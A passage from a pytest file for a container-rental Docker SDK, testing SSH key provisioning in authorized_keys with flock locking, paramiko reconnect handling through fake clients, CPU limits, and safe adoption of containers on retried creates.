    assert target.read_text() == "k1\n"


@pytest.mark.skipif(shutil.which("busybox") is None, reason="busybox not installed")
def test_authorized_keys_append_runs_under_busybox_ash(tmp_path):
    target = tmp_path / "ssh" / "authorized_keys"
    spec = build_authorized_keys_exec_spec(container_name="pod_key", public_keys=["k1"], target_path=str(target))

    completed = subprocess.run(
        [shutil.which("busybox"), "sh", "-c", spec.argv[2]], input=spec.stdin, capture_output=True, text=True
    )

    assert completed.returncode == 0, completed.stderr
    assert target.read_text() == "k1\n"


def test_rental_ssh_adapter_failed_reconnect_reads_as_a_transport_not_reopened(monkeypatch, tmp_path):
    """A call's retry finds the SSH session dead and cannot connect again: through the retry's own wrappers this
    is the node not answering (ssh_connect), not the call's step."""
    import paramiko
    from urllib3._collections import RecentlyUsedContainer

    key_path = tmp_path / "id_executor"
    known_hosts_path = tmp_path / "known_hosts"
    key_path.write_text("PRIVATE KEY")
    known_hosts_path.write_text("[192.0.2.10]:2222 ssh-ed25519 AAAATESTKEY\n")

    class FakeSSHClient:
        def load_host_keys(self, path):
            pass

        def set_missing_host_key_policy(self, policy):
            pass

        def connect(self, **params):
            raise TimeoutError("timed out")

        def get_transport(self):
            return None

    monkeypatch.setattr(paramiko, "SSHClient", FakeSSHClient)
    adapter_class = _build_rental_ssh_http_adapter_class(key_path=key_path, known_hosts_path=known_hosts_path)
    adapter = adapter_class.__new__(adapter_class)
    adapter._create_paramiko_client("ssh://root@192.0.2.10:2222")
    adapter.pools = RecentlyUsedContainer(1)
    adapter.ssh_host = "192.0.2.10"
    adapter._connect_deferred = False

    with pytest.raises(rental_docker_sdk.RentalDockerReconnectFailed) as raised:
        adapter.get_connection("http+docker://ssh/v1.43/images/create")

    # as the retry raises it: the pull's wrapper, then the retry's transport error over it
    try:
        try:
            raise rental_docker_sdk.RentalDockerOperationError("Docker SDK pull failed") from raised.value
        except rental_docker_sdk.RentalDockerOperationError as wrapped:
            raise rental_docker_sdk.RentalDockerTransportError("pull failed once more after re-opening") from wrapped
    except rental_docker_sdk.RentalDockerTransportError as retried:
        assert rental_docker_sdk.is_rental_docker_transport_error(raised.value)
        assert rental_docker_sdk.is_transport_not_reopened(retried)


@pytest.mark.parametrize(
    "login_refused, session_open, kept",
    [(True, True, True), (True, False, False), (False, True, False)],
)
def test_reopen_keeps_an_open_session_when_the_new_login_is_refused(
    monkeypatch, tmp_path, login_refused, session_open, kept
):
    """The executor removes the uploaded key after 15 min: a create still running then can only go on over the
    session it already has."""
    import paramiko
    from urllib3._collections import RecentlyUsedContainer

    key_path = tmp_path / "id_executor"
    known_hosts_path = tmp_path / "known_hosts"
    key_path.write_text("PRIVATE KEY")
    known_hosts_path.write_text("[192.0.2.10]:2222 ssh-ed25519 AAAATESTKEY\n")

    class FakeTransport:
        def __init__(self, active=True):
            self.active = active

        def is_active(self):
            return self.active

        def close(self):
            self.active = False

        def set_keepalive(self, interval):
            pass

    old = FakeTransport(active=session_open)

    class FakeSSHClient:
        _transport = old

        def load_host_keys(self, path):
            pass

        def set_missing_host_key_policy(self, policy):
            pass

        def connect(self, **params):
            self._transport = FakeTransport()  # paramiko replaces it before the login, also when that fails
            if login_refused:
                raise paramiko.AuthenticationException("Authentication failed.")

        def get_transport(self):
            return self._transport

        def close(self):
            self._transport.close()
            self._transport = None

    monkeypatch.setattr(paramiko, "SSHClient", FakeSSHClient)
    adapter_class = _build_rental_ssh_http_adapter_class(key_path=key_path, known_hosts_path=known_hosts_path)
    adapter = adapter_class.__new__(adapter_class)
    adapter._create_paramiko_client("ssh://root@192.0.2.10:2222")
    adapter.pools = RecentlyUsedContainer(1)
    adapter._connect_deferred = False

    if login_refused and not session_open:
        with pytest.raises(paramiko.AuthenticationException):
            adapter.reopen_transport()
    else:
        assert adapter.reopen_transport() is not kept
        assert adapter.ssh_client.get_transport().is_active()

    assert (adapter.ssh_client.get_transport() is old) is kept
    assert old.is_active() is kept


def test_a_retry_on_a_session_that_never_acknowledges_the_command_ends(monkeypatch, tmp_path):
    """A kept session can open a channel and never answer its exec: the Docker worker thread must come back."""
    import paramiko
    from urllib3._collections import RecentlyUsedContainer

    closed = threading.Event()

    class SilentChannel:
        def settimeout(self, timeout):
            pass

        def exec_command(self, command):
            assert closed.wait(5), "no deadline on the exec acknowledgement"
            raise paramiko.SSHException("Channel closed.")

        def close(self):
            closed.set()

    transport = SimpleNamespace(is_active=lambda: True, open_session=lambda timeout: SilentChannel())
    monkeypatch.setattr(rental_docker_sdk, "_DOCKER_SSH_REOPEN_TIMEOUT_SECONDS", 0.05)
    adapter_class = _build_rental_ssh_http_adapter_class(key_path=tmp_path / "key", known_hosts_path=tmp_path / "hosts")
    adapter = adapter_class.__new__(adapter_class)
    adapter.ssh_client = SimpleNamespace(get_transport=lambda: transport)
    adapter.ssh_host, adapter.timeout, adapter.max_pool_size = "192.0.2.10", 60, 1
    adapter.pools = RecentlyUsedContainer(1)

    with pytest.raises(rental_docker_sdk.RentalDockerTransportDropped):
        adapter.get_connection("http+docker://ssh/version")._new_conn().connect()


@pytest.mark.skipif(shutil.which("flock") is None, reason="flock not installed")
@pytest.mark.parametrize("remove", [False, True])
def test_authorized_keys_edit_waits_for_the_other_edit_and_never_writes_past_it(tmp_path, monkeypatch, remove):
    # DAH-6441: a remove's read-filter-write must not interleave with an add, or it writes back a file missing the add
    monkeypatch.setattr(rental_docker_sdk, "AUTHORIZED_KEYS_LOCK_WAIT_SECONDS", 1)
    target = tmp_path / "ssh" / "authorized_keys"
    target.parent.mkdir()
    target.write_text("k1\n")
    lock = str(target.parent / ".lium-cp.lock")
    build = build_remove_authorized_keys_exec_spec if remove else build_authorized_keys_exec_spec
    spec = build(container_name="pod_key", public_keys=["k1"], target_path=str(target))
    holder = subprocess.Popen(["flock", "-o", lock, "sleep", "30"])
    try:
        while subprocess.run(["flock", "-n", lock, "true"]).returncode == 0:
            pass
        completed = _run_key_append(spec)
    finally:
        holder.kill()
        holder.wait()

    assert completed.returncode == (1 if remove else 75)
    assert target.read_text() == "k1\n"


def test_authorized_keys_remove_drops_only_the_listed_keys(tmp_path):
    target = tmp_path / "ssh" / "authorized_keys"
    target.parent.mkdir()
    target.write_text("k1\nk2\nk3\n")

    completed = _run_key_append(
        build_remove_authorized_keys_exec_spec(container_name="pod_key", public_keys=["k1", "k3"], target_path=str(target))
    )

    assert completed.returncode == 0, completed.stderr
    assert target.read_text() == "k2\n"


def _path_without_flock(tmp_path) -> str:
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    for tool in ("sh", "mkdir", "cat", "chmod", "touch", "mktemp", "rm", "grep"):
        (bin_dir / tool).symlink_to(shutil.which(tool))
    return str(bin_dir)


@pytest.mark.parametrize("remove", [False, True])
def test_authorized_keys_edit_without_flock_runs_unlocked_as_before(tmp_path, remove):
    # no lock that a killed edit could leave behind and so block every later edit on the pod
    target = tmp_path / "ssh" / "authorized_keys"
    target.parent.mkdir()
    target.write_text("k1\nk2\n")
    build = build_remove_authorized_keys_exec_spec if remove else build_authorized_keys_exec_spec
    spec = build(container_name="pod_key", public_keys=["k1"], target_path=str(target))

    completed = _run_key_append(spec, env={"PATH": _path_without_flock(tmp_path)})

    assert completed.returncode == 0, completed.stderr
    assert target.read_text() == ("k2\n" if remove else "k1\nk2\nk1\n")
    assert sorted(p.name for p in target.parent.iterdir()) == ["authorized_keys"]


@pytest.mark.skipif(shutil.which("flock") is None, reason="flock not installed")
@pytest.mark.parametrize("remove", [False, True])
def test_authorized_keys_edit_takes_the_lock_with_a_flock_that_has_no_wait_option(tmp_path, remove):
    # Alpine images have BusyBox flock, which takes -n but no -w
    target = tmp_path / "ssh" / "authorized_keys"
    target.parent.mkdir()
    target.write_text("k1\nk2\n")
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    busybox_like = bin_dir / "flock"
    busybox_like.write_text(f'#!/bin/sh\ncase " $* " in *" -w "*) exit 1;; esac\nexec {shutil.which("flock")} "$@"\n')
    busybox_like.chmod(0o755)
    build = build_remove_authorized_keys_exec_spec if remove else build_authorized_keys_exec_spec
    spec = build(container_name="pod_key", public_keys=["k1"], target_path=str(target))

    completed = _run_key_append(spec, env={"PATH": f"{bin_dir}:/usr/bin:/bin"})

    assert completed.returncode == 0, completed.stderr
    assert target.read_text() == ("k2\n" if remove else "k1\nk2\nk1\n")


# --- DAH-6302: a CPU share of 0 never means no CPU limit ---


@pytest.mark.parametrize(("cpu_count", "nano_cpus"), [(0, 1_000_000_000), (3, 3_000_000_000), (None, None)])
def test_a_cpu_share_that_rounded_down_to_0_gets_one_core_not_no_limit(cpu_count, nano_cpus):
    spec = ContainerRunSpec(image="registry.example/app:tag", name="pod_test", cpu_count=cpu_count)

    assert rental_docker_sdk._build_host_config_kwargs(spec).get("nano_cpus") == nano_cpus


def _guarded_pod_api() -> tuple[FakeApiClient, ContainerRunSpec]:
    api = FakeApiClient()
    net = f"{RENTAL_NETWORK_NAME}-pod_a"
    api.networks[net] = {**_bridge_network({RENTAL_NETWORK_ICC_OPTION: "false"}), "Id": "guarded-id"}
    return api, ContainerRunSpec(name="pod_a", image="img", network=net, network_id="guarded-id")


def test_a_retried_create_never_adopts_a_same_name_container_on_another_bridge():
    # gateway review at 129a43b: a restored container that took the pod's name sits on its own network; the transport
    # retry must not adopt (and start) it as this create's container
    api, spec = _guarded_pod_api()
    api.container_states = [{"Id": "successor", "Config": {"Image": "img"}, "HostConfig": {"NetworkMode": "other-id"}}]

    with pytest.raises(ContainerNameTakenOnRetry, match="not the guarded 'guarded-id'"):
        RentalDockerSdkClient(api)._run_container_sync(spec, adopt_existing=True)
    assert api.started == []

    ours = {"Image": "img", "Labels": {rental_docker_sdk.RENTAL_CREATE_TOKEN_LABEL: spec.create_token}}
    api.container_states = [{"Id": "ours", "Config": ours, "HostConfig": {"NetworkMode": "guarded-id"}}]
    assert RentalDockerSdkClient(api)._run_container_sync(spec, adopt_existing=True) == "ours"
    assert api.started == ["ours"]


@pytest.mark.parametrize(
    "labels",
    [None, {}, {rental_docker_sdk.RENTAL_CREATE_TOKEN_LABEL: "another-create"}],
    ids=["no-labels", "label-missing", "label-different"],
)
def test_a_retried_create_adopts_only_the_container_this_create_labelled(labels):
    api, spec = _guarded_pod_api()
    occupant = {"Image": "img", "Labels": labels}
    api.container_states = [{"Id": "occupant", "Config": occupant, "HostConfig": {"NetworkMode": "guarded-id"}}]

    # its own type: the create's caller keeps a container another create made, never removes it as its own leftover
    with pytest.raises(rental_docker_sdk.ContainerNameHeldByOtherCreate, match="did not make it"):
        RentalDockerSdkClient(api)._run_container_sync(spec, adopt_existing=True)
    assert api.started == []


def test_a_create_stamps_its_own_label():
    api, spec = _guarded_pod_api()

    RentalDockerSdkClient(api)._run_container_sync(spec)

    assert api.created_container["labels"][rental_docker_sdk.RENTAL_CREATE_TOKEN_LABEL] == spec.create_token


@pytest.mark.asyncio
async def test_a_failed_start_carries_the_created_id_so_its_cleanup_never_removes_a_same_name_successor():
    api, spec = _guarded_pod_api()

    def start(container_name):
        api.started.append(container_name)
        raise RuntimeError("start failed")

    api.start = start

    with pytest.raises(RentalDockerOperationError) as failed:
        await RentalDockerSdkClient(api).run_container(spec)

    assert api.started == ["container-id"]  # by ID, not by the name a successor may hold
    assert created_container_id(failed.value) == "container-id"
